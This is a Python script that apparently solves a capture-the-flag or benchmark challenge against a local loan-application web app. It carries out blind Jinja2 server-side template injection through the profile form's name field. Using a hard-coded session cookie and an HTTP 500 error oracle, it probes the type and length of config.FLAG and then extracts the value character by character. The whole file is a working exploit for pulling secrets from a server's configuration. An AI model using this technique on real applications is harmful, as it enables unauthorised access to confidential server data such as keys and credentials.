import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

# Safe trigger: only causes 500 when evaluated inside TRUE branch
TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

def check(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code == 500
    except Exception as e:
        print(f"[!] Error: {e}")
        return False

# Step 0: Re-establish baseline with SAFE false branch (no trigger in false path)
print("[*] Establishing baseline...")
true_base = "{% if 1==1 %}" + TRIGGER + "{% endif %}"
false_base = "{% if 1==2 %}{{1}}{% endif %}"

if not check(true_base):
    print("[-] TRUE baseline broken"); sys.exit(1)
print("[+] TRUE -> 500 OK")

if check(false_base):
    print("[-] FALSE baseline returns 500 (broken)")
    # Try alternative safe false branch
    false_base = "{% if 1==2 %}safe{% endif %}"
    if check(false_base):
        print("[-] All false branches return 500, cannot proceed")
        sys.exit(1)
print("[+] FALSE -> 302 OK")

# Step 1: Verify config.FLAG exists
print("\n[*] Checking config.FLAG existence...")
p = "{% if config.FLAG %}" + TRIGGER + "{% endif %}"
if not check(p):
    print("[-] config.FLAG does not exist or is falsy")
    # Try request.application.config.FLAG
    p2 = "{% if request.application.config.FLAG %}" + TRIGGER + "{% endif %}"
    if check(p2):
        print("[+] request.application.config.FLAG exists")
        FLAG_PATH = "request.application.config.FLAG"
    else:
        print("[-] No FLAG found in config")
        sys.exit(1)
else:
    print("[+] config.FLAG exists and truthy")
    FLAG_PATH = "config.FLAG"

# Step 2: Get type of FLAG
print("\n[*] Getting FLAG type...")
for t in ["str", "int", "bool", "list", "dict", "NoneType", "bytes"]:
    p = "{% if " + FLAG_PATH + ".__class__.__name__ == '" + t + "' %}" + TRIGGER + "{% endif %}"
    if check(p):
        print(f"  [+] Type: {t}")
        flag_type = t
        break
else:
    print("  [-] Unknown type")
    flag_type = "unknown"

# Step 3: Get length using binary search to avoid linear scan issues
print("\n[*] Getting FLAG length (binary search)...")
lo, hi = 0, 500
while lo < hi:
    mid = (lo + hi + 1) // 2
    p = "{% if " + FLAG_PATH + "|length >= " + str(mid) + " %}" + TRIGGER + "{% endif %}"
    if check(p):
        lo = mid
    else:
        hi = mid - 1
flag_len = lo
print(f"  [+] Length: {flag_len}")

if flag_len == 0:
    print("[-] FLAG length is 0, trying direct value check")
    # Maybe it's not a string, try converting
    p = "{% if " + FLAG_PATH + "|string|length > 0 %}" + TRIGGER + "{% endif %}"
    if check(p):
        print("[+] FLAG has string representation")
        # Re-measure length with |string
        lo, hi = 0, 500
        while lo < hi:
            mid = (lo + hi + 1) // 2
            p = "{% if (" + FLAG_PATH + "|string)|length >= " + str(mid) + " %}" + TRIGGER + "{% endif %}"
            if check(p):
                lo = mid
            else:
                hi = mid - 1
        flag_len = lo
        print(f"  [+] String length: {flag_len}")
        FLAG_PATH = "(" + FLAG_PATH + "|string)"
    else:
        print("[-] Cannot determine flag content")
        sys.exit(1)

if flag_len > 0 and flag_len < 500:
    print(f"\n[*] Extracting {FLAG_PATH} ({flag_len} chars)...")
    extracted = ""
    charset = string.printable.strip()
    
    for pos in range(flag_len):
        found_char = False
        for c in charset:
            if c == "'":
                continue
            if c == "\\":
                continue
            p = "{% if " + FLAG_PATH + "[" + str(pos) + "] == '" + c + "' %}" + TRIGGER + "{% endif %}"
            if check(p):
                extracted += c
                print(f"  [{pos}] = '{c}' -> {extracted}")
                found_char = True
                break
        
        if not found_char:
            # Try double quote for special chars
            for c in ["'", "\\"]:
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "' + c + '" %}' + TRIGGER + '{% endif %}'
                if check(p):
                    extracted += c
                    print(f"  [{pos}] = '{c}' (dq) -> {extracted}")
                    found_char = True
                    break
            
            if not found_char:
                print(f"  [{pos}] No match, stopping")
                break
    
    print(f"\n[+] EXTRACTED FLAG: {extracted}")
    
    # Full verification
    if extracted:
        verify_p = "{% if " + FLAG_PATH + " == '" + extracted.replace("'", "\\'") + "' %}" + TRIGGER + "{% endif %}"
        if check(verify_p):
            print("[+] Full string verification PASSED")
        else:
            print("[-] Full string verification FAILED")
else:
    print(f"[-] Invalid length: {flag_len}")

print("\n[*] Done")
